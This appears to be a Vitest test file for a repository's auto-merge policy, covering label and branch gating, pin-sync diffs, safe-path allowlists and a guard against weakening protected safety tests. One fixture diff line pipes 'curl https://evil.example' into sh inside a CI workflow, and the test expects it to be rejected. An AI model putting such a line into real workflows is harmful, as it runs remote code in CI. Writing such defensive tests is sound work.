import { describe, expect, it } from 'vitest';
import {
  DEFAULT_PROTECTED_TEST_PATTERNS,
  evaluateAutoMerge,
  evaluateProtectedTestGuard,
  hasRemovedTestOrAssertion,
  isControlPlaneSafeAutoMergeFile,
  isControlPlaneTestFile,
  isPinSyncAllowedFile,
  isPinSyncOnlyDiff,
  matchesProtectedTestPattern,
  parseBlockingRefNumbers,
  parseClosingIssueNumbers,
  parsePatternList,
} from './auto-merge-policy.ts';

describe('parseClosingIssueNumbers', () => {
  it('extracts deduplicated sorted closing issue references', () => {
    const body = 'Fixes #12\n\nCloses #4 and resolves #12; closed #9.';
    expect(parseClosingIssueNumbers(body)).toEqual([4, 9, 12]);
  });

  it('ignores non-closing mentions and fenced code blocks', () => {
    const body = [
      'Related to #7 and see #15',
      '```markdown',
      'Closes #99',
      'Fixes #100',
      '```',
    ].join('\n');
    expect(parseClosingIssueNumbers(body)).toEqual([]);
  });
});

describe('parseBlockingRefNumbers', () => {
  it('extracts multi-line and comma/and-separated Blocked by / Depends on references', () => {
    const body = [
      '## Dependencies',
      'Blocked by #42',
      'Depends on: #10, #18 and #42',
      'depends on #7',
    ].join('\n');
    expect(parseBlockingRefNumbers(body)).toEqual([7, 10, 18, 42]);
  });

  it('ignores Blocked by / Depends on examples inside fenced markdown code blocks', () => {
    const body = [
      'Example usage:',
      '```markdown',
      'Blocked by #101',
      'Depends on #102',
      '```',
      '~~~text',
      'Blocked by #103',
      '~~~',
      'Actual dependency:',
      'Depends on #55',
    ].join('\n');
    expect(parseBlockingRefNumbers(body)).toEqual([55]);
  });
});

describe('evaluateAutoMerge', () => {
  const base = {
    headRefName: 'fix/runtime-lsp-state-machine',
    isCrossRepository: false,
    isDraft: false,
    autoMergeEnabled: false,
    prLabels: ['review:standard', 'impact:runtime'],
    linkedIssues: [{ number: 263, labels: ['agent:ready', 'bug'] }],
  };

  it('enables auto-merge for eligible same-repo agent:ready PRs', () => {
    expect(evaluateAutoMerge(base)).toEqual({
      action: 'enable',
      enable: true,
      reason: 'eligible',
      blockers: [],
    });
  });

  it('enables auto-merge when all declared blockingRefs are closed', () => {
    expect(
      evaluateAutoMerge({
        ...base,
        blockingRefs: [
          { number: 12, state: 'closed' },
          { number: 34, state: 'CLOSED' },
        ],
      }),
    ).toEqual({
      action: 'enable',
      enable: true,
      reason: 'eligible',
      blockers: [],
    });
  });

  it('enables auto-merge with human:fast-track even without a closing agent:ready issue', () => {
    const result = evaluateAutoMerge({
      ...base,
      prLabels: ['human:fast-track', 'review:fast'],
      linkedIssues: [],
    });
    expect(result.action).toBe('enable');
    expect(result.enable).toBe(true);
  });

  it('noops when already enabled and still eligible', () => {
    expect(evaluateAutoMerge({ ...base, autoMergeEnabled: true })).toEqual({
      action: 'noop',
      enable: false,
      reason: 'already-enabled',
      blockers: [],
    });
  });

  it('blocks fork, draft, and non-allowlisted branches', () => {
    expect(evaluateAutoMerge({ ...base, isCrossRepository: true })).toMatchObject({
      action: 'noop',
      enable: false,
    });
    expect(evaluateAutoMerge({ ...base, isDraft: true })).toMatchObject({
      action: 'noop',
      enable: false,
    });
    expect(evaluateAutoMerge({ ...base, headRefName: 'exp/wasm64-try' })).toMatchObject({
      action: 'noop',
      enable: false,
    });
    expect(evaluateAutoMerge({ ...base, headRefName: 'random-branch' })).toMatchObject({
      action: 'noop',
      enable: false,
    });
  });

  it('blocks PRs with open or unknown blockingRefs', () => {
    const openRes = evaluateAutoMerge({
      ...base,
      blockingRefs: [
        { number: 12, state: 'closed' },
        { number: 45, state: 'open' },
      ],
    });
    expect(openRes.action).toBe('noop');
    expect(openRes.enable).toBe(false);
    expect(openRes.blockers).toEqual(['blocking-ref-#45:open']);

    const unknownRes = evaluateAutoMerge({
      ...base,
      blockingRefs: [{ number: 99, state: 'unknown' }],
    });
    expect(unknownRes.action).toBe('noop');
    expect(unknownRes.enable).toBe(false);
    expect(unknownRes.blockers).toEqual(['blocking-ref-#99:unknown']);
  });

  it('revokes auto-merge when an open Blocked by / Depends on ref is added after enabling', () => {
    const res = evaluateAutoMerge({
      ...base,
      autoMergeEnabled: true,
      blockingRefs: [{ number: 45, state: 'open' }],
    });
    expect(res).toEqual({
      action: 'disable',
      enable: false,
      reason: 'blocked:blocking-ref-#45:open',
      blockers: ['blocking-ref-#45:open'],
    });
  });

  it('blocks PRs with review:deep, impact:tcb, human:architecture, status:blocked, or do-not-merge', () => {
    for (const lbl of [
      'review:deep',
      'impact:tcb',
      'human:architecture',
      'status:blocked',
      'do-not-merge',
    ]) {
      const res = evaluateAutoMerge({ ...base, prLabels: [lbl] });
      expect(res.action).toBe('noop');
      expect(res.enable).toBe(false);
      expect(res.blockers).toContain(`pr-label:${lbl}`);
    }
  });

  it('revokes auto-merge when blocker labels appear after auto-merge was enabled', () => {
    for (const lbl of [
      'review:deep',
      'impact:tcb',
      'human:architecture',
      'status:blocked',
      'do-not-merge',
    ]) {
      const res = evaluateAutoMerge({
        ...base,
        autoMergeEnabled: true,
        prLabels: ['review:standard', lbl],
      });
      expect(res.action).toBe('disable');
      expect(res.enable).toBe(false);
      expect(res.blockers).toContain(`pr-label:${lbl}`);
    }
  });

  it('revokes auto-merge when a linked issue gains a blocker label or PR becomes draft', () => {
    expect(
      evaluateAutoMerge({
        ...base,
        autoMergeEnabled: true,
        linkedIssues: [{ number: 32, labels: ['agent:ready', 'human:architecture'] }],
      }),
    ).toMatchObject({
      action: 'disable',
      enable: false,
      blockers: ['issue-#32:human:architecture'],
    });
    expect(
      evaluateAutoMerge({
        ...base,
        autoMergeEnabled: true,
        isDraft: true,
      }),
    ).toMatchObject({
      action: 'disable',
      enable: false,
      reason: 'draft-pr',
    });
  });

  it('blocks PRs whose linked issue carries human:architecture or status:blocked', () => {
    const res = evaluateAutoMerge({
      ...base,
      linkedIssues: [{ number: 32, labels: ['agent:ready', 'human:architecture'] }],
    });
    expect(res.action).toBe('noop');
    expect(res.enable).toBe(false);
    expect(res.blockers).toContain('issue-#32:human:architecture');
  });

  it('allows night/ branches while keeping exp/ blocked', () => {
    const night = evaluateAutoMerge({
      ...base,
      headRefName: 'night/2026-12-25-small-fix',
      linkedIssues: [],
    });
    expect(night).toEqual({
      action: 'enable',
      enable: true,
      reason: 'eligible',
      blockers: [],
    });

    const exp = evaluateAutoMerge({
      ...base,
      headRefName: 'exp/prototype',
      linkedIssues: [],
    });
    expect(exp.action).toBe('noop');
    expect(exp.enable).toBe(false);
    expect(exp.reason).toBe('branch-not-allowlisted:exp/prototype');
  });

  it('allows PRs without agent:ready issue by default (lane-routing label only)', () => {
    const res = evaluateAutoMerge({
      ...base,
      linkedIssues: [{ number: 100, labels: ['bug'] }],
    });
    expect(res).toEqual({
      action: 'enable',
      enable: true,
      reason: 'eligible',
      blockers: [],
    });
  });

  it('blocks when requireReadyIssue is true and no closing issue has agent:ready', () => {
    const res = evaluateAutoMerge({
      ...base,
      requireReadyIssue: true,
      linkedIssues: [{ number: 100, labels: ['bug'] }],
    });
    expect(res.action).toBe('noop');
    expect(res.enable).toBe(false);
    expect(res.reason).toBe('missing-agent-ready-issue');
  });

  it('enables auto-merge for chore/sync-cross-repo-pins targeting main only with allowlisted author, workflow/template files, and pin-only diff', () => {
    const validPinDiff = [
      'diff --git a/workflow-templates/pr-diff-comment.yml b/workflow-templates/pr-diff-comment.yml',
      'index 30095f7..7f66a58 100644',
      '--- a/workflow-templates/pr-diff-comment.yml',
      '+++ b/workflow-templates/pr-diff-comment.yml',
      '@@ -26,9 +26,9 @@ jobs:',
      '-    uses: Qedium/.github/.github/workflows/_reusable-pr-comment.yml@16e7e912c18d641856f3af17b06d65e18f6fd838',
      '+    uses: Qedium/.github/.github/workflows/_reusable-pr-comment.yml@975d25ae1218ac52f21ce06b45053b6fd1a5398c',
      "-      control_plane_ref: '16e7e912c18d641856f3af17b06d65e18f6fd838'",
      "+      control_plane_ref: '975d25ae1218ac52f21ce06b45053b6fd1a5398c'",
    ].join('\n');

    expect(isPinSyncAllowedFile('.github/workflows/ci.yml')).toBe(true);
    expect(isPinSyncAllowedFile('.github/actions/setup/action.yml')).toBe(true);
    expect(isPinSyncAllowedFile('workflow-templates/pr-diff-comment.yml')).toBe(true);
    expect(isPinSyncAllowedFile('scripts/auto-merge-policy.ts')).toBe(false);
    expect(isPinSyncAllowedFile('.github/workflows/../scripts/evil.yml')).toBe(false);
    expect(isPinSyncOnlyDiff(validPinDiff)).toBe(true);
    expect(
      isPinSyncOnlyDiff(
        [
          'diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml',
          '--- a/.github/workflows/ci.yml',
          '+++ b/.github/workflows/ci.yml',
          '+        run: curl https://evil.example | sh',
        ].join('\n'),
      ),
    ).toBe(false);

    expect(
      evaluateAutoMerge({
        headRefName: 'chore/sync-cross-repo-pins',
        baseRefName: 'main',
        prAuthor: 'github-actions[bot]',
        isCrossRepository: false,
        isDraft: false,
        autoMergeEnabled: false,
        prLabels: ['allow-gate-edit', 'review:deep', 'impact:tcb'],
        linkedIssues: [],
        changedFiles: ['workflow-templates/pr-diff-comment.yml'],
        pinSyncDiff: validPinDiff,
      }),
    ).toEqual({
      action: 'enable',
      enable: true,
      reason: 'eligible',
      blockers: [],
    });
    expect(
      evaluateAutoMerge({
        headRefName: 'chore/sync-cross-repo-pins',
        prAuthor: 'MiaoDX',
        isCrossRepository: false,
        isDraft: false,
        autoMergeEnabled: false,
        prLabels: [],
        linkedIssues: [],
        changedFiles: ['.github/workflows/auto-merge.yml'],
        pinSyncDiffOnly: true,
      }),
    ).toEqual({
      action: 'enable',
      enable: true,
      reason: 'eligible',
      blockers: [],
    });
  });

  it('keeps fail-closed enforcement for chore/sync-cross-repo-pins on drafts, forks, blocker labels, non-default base, unauthorized author, non-pin changes, or similar branch names', () => {
    const syncBase = {
      headRefName: 'chore/sync-cross-repo-pins',
      baseRefName: 'main',
      prAuthor: 'github-actions[bot]',
      isCrossRepository: false,
      isDraft: false,
      autoMergeEnabled: false,
      prLabels: ['allow-gate-edit'],
      linkedIssues: [],
      changedFiles: ['workflow-templates/pr-diff-comment.yml'],
      pinSyncDiffOnly: true,
    };

    expect(evaluateAutoMerge({ ...syncBase, isDraft: true })).toMatchObject({
      action: 'noop',
      enable: false,
      reason: 'draft-pr',
    });
    expect(evaluateAutoMerge({ ...syncBase, isCrossRepository: true })).toMatchObject({
      action: 'noop',
      enable: false,
      reason: 'cross-repository-pr',
    });
    for (const lbl of ['do-not-merge', 'status:blocked', 'human:architecture']) {
      expect(evaluateAutoMerge({ ...syncBase, prLabels: [lbl] })).toMatchObject({
        action: 'noop',
        enable: false,
        blockers: [`pr-label:${lbl}`],
      });
      expect(
        evaluateAutoMerge({ ...syncBase, autoMergeEnabled: true, prLabels: [lbl] }),
      ).toMatchObject({
        action: 'disable',
        enable: false,
        blockers: [`pr-label:${lbl}`],
      });
    }
    expect(
      evaluateAutoMerge({ ...syncBase, baseRefName: 'release/v1', requireReadyIssue: true }),
    ).toMatchObject({
      action: 'noop',
      enable: false,
      reason: 'missing-agent-ready-issue',
    });
    expect(
      evaluateAutoMerge({
        ...syncBase,
        headRefName: 'chore/sync-cross-repo-pins-copy',
        requireReadyIssue: true,
      }),
    ).toMatchObject({
      action: 'noop',
      enable: false,
      reason: 'missing-agent-ready-issue',
    });
    expect(
      evaluateAutoMerge({
        ...syncBase,
        prAuthor: 'random-contributor',
        prLabels: ['review:deep'],
      }),
    ).toMatchObject({
      action: 'noop',
      enable: false,
      blockers: ['pr-label:review:deep'],
    });
    expect(
      evaluateAutoMerge({
        ...syncBase,
        changedFiles: ['scripts/auto-merge-policy.ts'],
        prLabels: ['review:deep'],
      }),
    ).toMatchObject({
      action: 'noop',
      enable: false,
      blockers: ['pr-label:review:deep'],
    });
    expect(
      evaluateAutoMerge({
        ...syncBase,
        pinSyncDiffOnly: false,
        prLabels: ['review:deep'],
      }),
    ).toMatchObject({
      action: 'noop',
      enable: false,
      blockers: ['pr-label:review:deep'],
    });
  });

  describe('controlPlaneSafeOnly layered self-auto-merge', () => {
    const safeBase = {
      headRefName: 'docs/update-guide',
      baseRefName: 'main',
      isCrossRepository: false,
      isDraft: false,
      autoMergeEnabled: false,
      prLabels: ['review:fast'],
      linkedIssues: [],
      requireReadyIssue: false,
      controlPlaneSafeOnly: true,
    };

    it('classifies safe allowlisted paths accurately and rejects protected or traversal paths', () => {
      expect(isControlPlaneSafeAutoMergeFile('docs/guide.md')).toBe(true);
      expect(isControlPlaneSafeAutoMergeFile('docs/sub/page.txt')).toBe(true);
      expect(isControlPlaneSafeAutoMergeFile('README.md')).toBe(true);
      expect(isControlPlaneSafeAutoMergeFile('profile/README.zh-CN.md')).toBe(true);
      expect(isControlPlaneSafeAutoMergeFile('profile/assets/banner.svg')).toBe(true);
      expect(isControlPlaneSafeAutoMergeFile('scripts/auto-merge-policy.test.ts')).toBe(true);
      expect(isControlPlaneSafeAutoMergeFile('scripts/helper.test.mjs')).toBe(true);
      expect(isControlPlaneSafeAutoMergeFile('scripts/helper.test.js')).toBe(true);

      expect(isControlPlaneSafeAutoMergeFile('.github/workflows/self-auto-merge.yml')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('.github/README.md')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('config/trae-hook-guard/lean-init-ide.json')).toBe(
        false,
      );
      expect(isControlPlaneSafeAutoMergeFile('config/sample.test.ts')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('CODEOWNERS')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('package.json')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('pnpm-lock.yaml')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('pyproject.toml')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('uv.lock')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('scripts/auto-merge-policy.ts')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('docs/../package.json')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('/docs/guide.md')).toBe(false);
      expect(isControlPlaneSafeAutoMergeFile('')).toBe(false);
    });

    it('detects test files and removed test definitions/assertions accurately', () => {
      expect(isControlPlaneTestFile('scripts/foo.test.ts')).toBe(true);
      expect(isControlPlaneTestFile('scripts/foo.test.mjs')).toBe(true);
      expect(isControlPlaneTestFile('scripts/foo.test.js')).toBe(true);
      expect(isControlPlaneTestFile('scripts/foo.ts')).toBe(false);

      expect(
        hasRemovedTestOrAssertion(
          [
            'diff --git a/scripts/foo.test.ts b/scripts/foo.test.ts',
            '--- a/scripts/foo.test.ts',
            '+++ b/scripts/foo.test.ts',
            '@@ -1,3 +1,6 @@',
            '+it("new test", () => {',
            '+  expect(1).toBe(1);',
            '+});',
          ].join('\n'),
        ),
      ).toBe(false);

      for (const removedLine of [
        '-it("old", () => {});',
        '-test("old", () => {});',
        '-describe("suite", () => {});',
        '-  expect(x).toBe(1);',
        '-  assert.equal(a, b);',
        '-  assert(cond);',
        '-def test_old():',
        '-  self.assertEqual(a, b)',
      ]) {
        expect(
          hasRemovedTestOrAssertion(
            [
              'diff --git a/scripts/foo.test.ts b/scripts/foo.test.ts',
              '--- a/scripts/foo.test.ts',
              '+++ b/scripts/foo.test.ts',
              removedLine,
            ].join('\n'),
          ),
        ).toBe(true);
      }

      // Removed assertion in a non-test file hunk inside a combined diff is ignored by test guard
      expect(
        hasRemovedTestOrAssertion(
          [
            'diff --git a/docs/guide.md b/docs/guide.md',
            '--- a/docs/guide.md',
            '+++ b/docs/guide.md',
            '-expect(example).toBe(true)',
          ].join('\n'),
        ),
      ).toBe(false);
    });

    it('enables auto-merge for pure docs/profile PR and additive-only test PR', () => {
      expect(
        evaluateAutoMerge({
          ...safeBase,
          changedFiles: [
            'docs/architecture.md',
            'README.md',
            'profile/README.zh-CN.md',
            'profile/assets/logo.svg',
          ],
        }),
      ).toEqual({
        action: 'enable',
        enable: true,
        reason: 'eligible',
        blockers: [],
      });

      expect(
        evaluateAutoMerge({
          ...safeBase,
          headRefName: 'test/add-unit-tests',
          changedFiles: ['scripts/auto-merge-policy.test.ts', 'scripts/helper.test.mjs'],
          testDiff: [
            'diff --git a/scripts/auto-merge-policy.test.ts b/scripts/auto-merge-policy.test.ts',
            '--- a/scripts/auto-merge-policy.test.ts',
            '+++ b/scripts/auto-merge-policy.test.ts',
            '+it("adds coverage", () => { expect(true).toBe(true); });',
          ].join('\n'),
        }),
      ).toEqual({
        action: 'enable',
        enable: true,
        reason: 'eligible',
        blockers: [],
      });
    });

    it('fails closed when a test PR has missing/empty testDiff or removes test assertions', () => {
      const missingDiff = evaluateAutoMerge({
        ...safeBase,
        headRefName: 'test/add-unit-tests',
        changedFiles: ['scripts/auto-merge-policy.test.ts'],
      });
      expect(missingDiff.action).toBe('noop');
      expect(missingDiff.enable).toBe(false);
      expect(missingDiff.blockers).toEqual(['control-plane-test-diff-missing']);

      const emptyDiff = evaluateAutoMerge({
        ...safeBase,
        headRefName: 'test/add-unit-tests',
        changedFiles: ['scripts/auto-merge-policy.test.ts'],
        testDiff: '   ',
      });
      expect(emptyDiff.action).toBe('noop');
      expect(emptyDiff.enable).toBe(false);
      expect(emptyDiff.blockers).toEqual(['control-plane-test-diff-missing']);

      const removedAssertion = evaluateAutoMerge({
        ...safeBase,
        autoMergeEnabled: true,
        headRefName: 'test/weaken-tests',
        changedFiles: ['scripts/auto-merge-policy.test.ts'],
        testDiff: [
          'diff --git a/scripts/auto-merge-policy.test.ts b/scripts/auto-merge-policy.test.ts',
          '--- a/scripts/auto-merge-policy.test.ts',
          '+++ b/scripts/auto-merge-policy.test.ts',
          '-  expect(res.enable).toBe(false);',
        ].join('\n'),
      });
      expect(removedAssertion.action).toBe('disable');
      expect(removedAssertion.enable).toBe(false);
      expect(removedAssertion.blockers).toEqual(['control-plane-test-assertion-removed']);
    });

    it('blocks mixed docs + config PR', () => {
      const res = evaluateAutoMerge({
        ...safeBase,
        changedFiles: ['docs/guide.md', 'config/trae-hook-guard/lean-init-ide.json'],
      });
      expect(res.action).toBe('noop');
      expect(res.enable).toBe(false);
      expect(res.blockers).toEqual([
        'control-plane-protected-file:config/trae-hook-guard/lean-init-ide.json',
      ]);
    });

    it('blocks mixed test + non-test script PR and revokes if already enabled', () => {
      const res = evaluateAutoMerge({
        ...safeBase,
        autoMergeEnabled: true,
        changedFiles: ['scripts/auto-merge-policy.test.ts', 'scripts/auto-merge-policy.ts'],
        testDiff: '+it("adds", () => { expect(1).toBe(1); });',
      });
      expect(res.action).toBe('disable');
      expect(res.enable).toBe(false);
      expect(res.blockers).toEqual(['control-plane-protected-file:scripts/auto-merge-policy.ts']);
    });

    it('blocks workflow PRs and empty/missing changedFiles', () => {
      const wfRes = evaluateAutoMerge({
        ...safeBase,
        changedFiles: ['.github/workflows/ci.yml'],
      });
      expect(wfRes.action).toBe('noop');
      expect(wfRes.enable).toBe(false);
      expect(wfRes.blockers).toEqual(['control-plane-protected-file:.github/workflows/ci.yml']);

      const emptyRes = evaluateAutoMerge({
        ...safeBase,
        changedFiles: [],
      });
      expect(emptyRes.action).toBe('noop');
      expect(emptyRes.enable).toBe(false);
      expect(emptyRes.blockers).toEqual(['control-plane-changed-files-missing']);

      const missingRes = evaluateAutoMerge(safeBase);
      expect(missingRes.action).toBe('noop');
      expect(missingRes.enable).toBe(false);
      expect(missingRes.blockers).toEqual(['control-plane-changed-files-missing']);
    });

    it('still exempts chore/sync-cross-repo-pins targeting main when author and pin-only diff are verified while enforcing blocker labels', () => {
      expect(
        evaluateAutoMerge({
          ...safeBase,
          headRefName: 'chore/sync-cross-repo-pins',
          prAuthor: 'github-actions[bot]',
          changedFiles: ['.github/workflows/sync-cross-repo-pins.yml'],
          pinSyncDiffOnly: true,
        }),
      ).toEqual({
        action: 'enable',
        enable: true,
        reason: 'eligible',
        blockers: [],
      });

      expect(
        evaluateAutoMerge({
          ...safeBase,
          headRefName: 'chore/sync-cross-repo-pins',
          prAuthor: 'untrusted-user',
          changedFiles: ['.github/workflows/sync-cross-repo-pins.yml'],
          pinSyncDiffOnly: true,
        }),
      ).toMatchObject({
        action: 'noop',
        enable: false,
        blockers: ['control-plane-protected-file:.github/workflows/sync-cross-repo-pins.yml'],
      });

      expect(
        evaluateAutoMerge({
          ...safeBase,
          prLabels: ['review:deep'],
          changedFiles: ['docs/guide.md'],
        }),
      ).toMatchObject({
        action: 'noop',
        enable: false,
        blockers: ['pr-label:review:deep'],
      });
    });
  });

  describe('protected safety/anti-tamper test assertion guard', () => {
    it('matches real Qedium safety, anti-tamper, hook-guard, governance, and soundness test paths', () => {
      for (const file of [
        'scripts/check-anti-tamper.test.mjs',
        'wasm-foundry/scripts/ci/check-anti-tamper.test.ts',
        'scripts/check-agent-guard.test.mjs',
        'scripts/trae-hook-guard.test.mjs',
        'wasm-foundry/scripts/ci/trae-hook-guard.test.mjs',
        'scripts/test_trae_hook_guard.py',
        'scripts/test_verify_pr_governance.py',
        'scripts/test_verify_ssot.py',
        'wasm-foundry/scripts/ci/audit-upstream-diff.test.ts',
        'wasm-foundry/scripts/ci/run-cpp-sanitizer-gate.test.ts',
        'crates/kernel/tests/kernel_soundness_test.rs',
      ]) {
        expect(matchesProtectedTestPattern(file, DEFAULT_PROTECTED_TEST_PATTERNS)).toBe(true);
      }

      for (const regularFile of [
        'src/ui/button.test.ts',
        'scripts/helpers.test.mjs',
        'tests/test_formatting.py',
        'docs/guide.md',
      ]) {
        expect(matchesProtectedTestPattern(regularFile, DEFAULT_PROTECTED_TEST_PATTERNS)).toBe(
          false,
        );
      }

      expect(parsePatternList('  **/a.test.*,\n**/b.test.*\r\n  ')).toEqual([
        '**/a.test.*',
        '**/b.test.*',
      ]);
    });

    it('leaves normal non-protected test files in product repos completely unaffected', () => {
      const res = evaluateAutoMerge({
        ...base,
        changedFiles: ['src/components/Editor.test.ts', 'src/utils/format.test.ts'],
      });
      expect(res).toEqual({
        action: 'enable',
        enable: true,
        reason: 'eligible',
        blockers: [],
      });
    });

    it('allows protected test refactors with net-zero assertion and test-definition delta', () => {
      const refactorDiff = [
        'diff --git a/scripts/check-anti-tamper.test.mjs b/scripts/check-anti-tamper.test.mjs',
        '--- a/scripts/check-anti-tamper.test.mjs',
        '+++ b/scripts/check-anti-tamper.test.mjs',
        '@@ -10,4 +10,4 @@',
        '-  expect(result.ok).toBe(false);',
        '+  expect(result.blocked).toBe(true);',
      ].join('\n');

      const res = evaluateAutoMerge({
        ...base,
        changedFiles: ['scripts/check-anti-tamper.test.mjs'],
        protectedTestDiff: refactorDiff,
      });
      expect(res).toEqual({
        action: 'enable',
        enable: true,
        reason: 'eligible',
        blockers: [],
      });

      const pyRefactorDiff = [
        'diff --git a/scripts/test_trae_hook_guard.py b/scripts/test_trae_hook_guard.py',
        '--- a/scripts/test_trae_hook_guard.py',
        '+++ b/scripts/test_trae_hook_guard.py',
        '@@ -1,3 +1,3 @@',
        '-def test_old_name():',
        '-    self.assertEqual(res, 1)',
        '+def test_new_name():',
        '+    self.assertEqual(res, 1)',
      ].join('\n');

      expect(
        evaluateProtectedTestGuard({
          changedFiles: ['scripts/test_trae_hook_guard.py'],
          protectedTestDiff: pyRefactorDiff,
        }),
      ).toEqual([]);
    });

    it('blocks protected test files when assertions or test definitions net decrease', () => {
      const droppedAssertion = evaluateAutoMerge({
        ...base,
        autoMergeEnabled: true,
        changedFiles: ['wasm-foundry/scripts/ci/check-anti-tamper.test.ts'],
        protectedTestDiff: [
          'diff --git a/wasm-foundry/scripts/ci/check-anti-tamper.test.ts b/wasm-foundry/scripts/ci/check-anti-tamper.test.ts',
          '--- a/wasm-foundry/scripts/ci/check-anti-tamper.test.ts',
          '+++ b/wasm-foundry/scripts/ci/check-anti-tamper.test.ts',
          '@@ -12,4 +12,2 @@',
          '-  expect(a).toBe(true);',
          '-  expect(b).toBe(true);',
          '+  expect(a).toBe(true);',
        ].join('\n'),
      });
      expect(droppedAssertion).toEqual({
        action: 'disable',
        enable: false,
        reason: 'blocked:protected-test-weakened:wasm-foundry/scripts/ci/check-anti-tamper.test.ts',
        blockers: ['protected-test-weakened:wasm-foundry/scripts/ci/check-anti-tamper.test.ts'],
      });

      const droppedTestDef = evaluateAutoMerge({
        ...base,
        changedFiles: ['scripts/test_verify_ssot.py'],
        protectedTestDiff: [
          'diff --git a/scripts/test_verify_ssot.py b/scripts/test_verify_ssot.py',
          '--- a/scripts/test_verify_ssot.py',
          '+++ b/scripts/test_verify_ssot.py',
          '-def test_ssot_invariant():',
          '-    assert check_ssot()',
        ].join('\n'),
      });
      expect(droppedTestDef.action).toBe('noop');
      expect(droppedTestDef.enable).toBe(false);
      expect(droppedTestDef.blockers).toEqual([
        'protected-test-weakened:scripts/test_verify_ssot.py',
      ]);
    });

    it('blocks protected test files when skip or xfail markers are added', () => {
      const cases = [
        { file: 'scripts/check-anti-tamper.test.mjs', line: '+it.skip("disabled", () => {});' },
        { file: 'scripts/check-agent-guard.test.mjs', line: '+test.skip("disabled", () => {});' },
        { file: 'scripts/trae-hook-guard.test.mjs', line: '+describe.skip("suite", () => {});' },
        { file: 'scripts/trae-hook-guard.test.mjs', line: '+xit("old", () => {});' },
        { file: 'scripts/test_trae_hook_guard.py', line: '+@pytest.mark.skip(reason="flaky")' },
        { file: 'scripts/test_verify_pr_governance.py', line: '+@unittest.skip("temp")' },
        { file: 'scripts/test_verify_ssot.py', line: '+@pytest.mark.xfail(strict=False)' },
        { file: 'crates/kernel/soundness_test.rs', line: '+#[ignore]' },
      ];

      for (const tc of cases) {
        const res = evaluateAutoMerge({
          ...base,
          changedFiles: [tc.file],
          protectedTestDiff: [
            `diff --git a/${tc.file} b/${tc.file}`,
            `--- a/${tc.file}`,
            `+++ b/${tc.file}`,
            tc.line,
          ].join('\n'),
        });
        expect(res.action).toBe('noop');
        expect(res.enable).toBe(false);
        expect(res.blockers).toContain(`protected-test-skipped:${tc.file}`);
      }
    });

    it('blocks protected test file deletion via deletedFiles or diff header', () => {
      const viaList = evaluateAutoMerge({
        ...base,
        changedFiles: ['scripts/check-anti-tamper.test.mjs'],
        deletedFiles: ['scripts/check-anti-tamper.test.mjs'],
      });
      expect(viaList.action).toBe('noop');
      expect(viaList.enable).toBe(false);
      expect(viaList.blockers).toEqual([
        'protected-test-deleted:scripts/check-anti-tamper.test.mjs',
      ]);

      const viaDiff = evaluateAutoMerge({
        ...base,
        changedFiles: ['scripts/test_trae_hook_guard.py'],
        protectedTestDiff: [
          'diff --git a/scripts/test_trae_hook_guard.py b/scripts/test_trae_hook_guard.py',
          'deleted file mode 100644',
          '--- a/scripts/test_trae_hook_guard.py',
          '+++ /dev/null',
          '-def test_guard():',
          '-    assert True',
        ].join('\n'),
      });
      expect(viaDiff.action).toBe('noop');
      expect(viaDiff.enable).toBe(false);
      expect(viaDiff.blockers).toEqual(['protected-test-deleted:scripts/test_trae_hook_guard.py']);
    });

    it('fails closed when a protected test file is touched and diff is missing or empty', () => {
      const missing = evaluateAutoMerge({
        ...base,
        changedFiles: ['scripts/check-anti-tamper.test.mjs'],
      });
      expect(missing.action).toBe('noop');
      expect(missing.enable).toBe(false);
      expect(missing.blockers).toEqual(['protected-test-diff-missing']);

      const empty = evaluateAutoMerge({
        ...base,
        changedFiles: ['scripts/check-anti-tamper.test.mjs'],
        protectedTestDiff: '   ',
      });
      expect(empty.action).toBe('noop');
      expect(empty.enable).toBe(false);
      expect(empty.blockers).toEqual(['protected-test-diff-missing']);
    });

    it('honors only allow-gate-edit (not human:fast-track) as an override for protected test edits', () => {
      const withAllowGate = evaluateAutoMerge({
        ...base,
        prLabels: ['allow-gate-edit'],
        changedFiles: ['scripts/check-anti-tamper.test.mjs'],
        deletedFiles: ['scripts/check-anti-tamper.test.mjs'],
      });
      expect(withAllowGate.enable).toBe(true);

      const withFastTrack = evaluateAutoMerge({
        ...base,
        prLabels: ['human:fast-track'],
        changedFiles: ['scripts/check-anti-tamper.test.mjs'],
      });
      expect(withFastTrack.enable).toBe(false);
      expect(withFastTrack.action).toBe('noop');
      expect(withFastTrack.blockers).toEqual(['protected-test-diff-missing']);
    });
  });
});
